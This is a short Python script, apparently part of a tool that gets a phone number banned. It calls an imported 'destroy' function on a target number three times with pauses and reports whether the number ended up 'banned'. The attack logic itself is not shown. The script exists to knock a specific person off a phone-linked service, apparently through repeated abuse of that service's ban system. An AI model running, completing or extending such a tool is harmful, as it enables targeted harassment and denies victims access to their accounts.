"""
Permanentbanned.py - 3-wave destroy, cooled down between waves.
"""

import time
from Destroyer import destroy


def permanent_ban(number: str, cc: str = "91") -> dict:
    waves = []
    for _ in range(3):
        waves.append(destroy(number, cc))
        time.sleep(2)
    return {
        "mode": "permanent",
        "number": number,
        "cc": cc,
        "banned": any(w.get("banned") for w in waves),
        "waves": waves,
    }
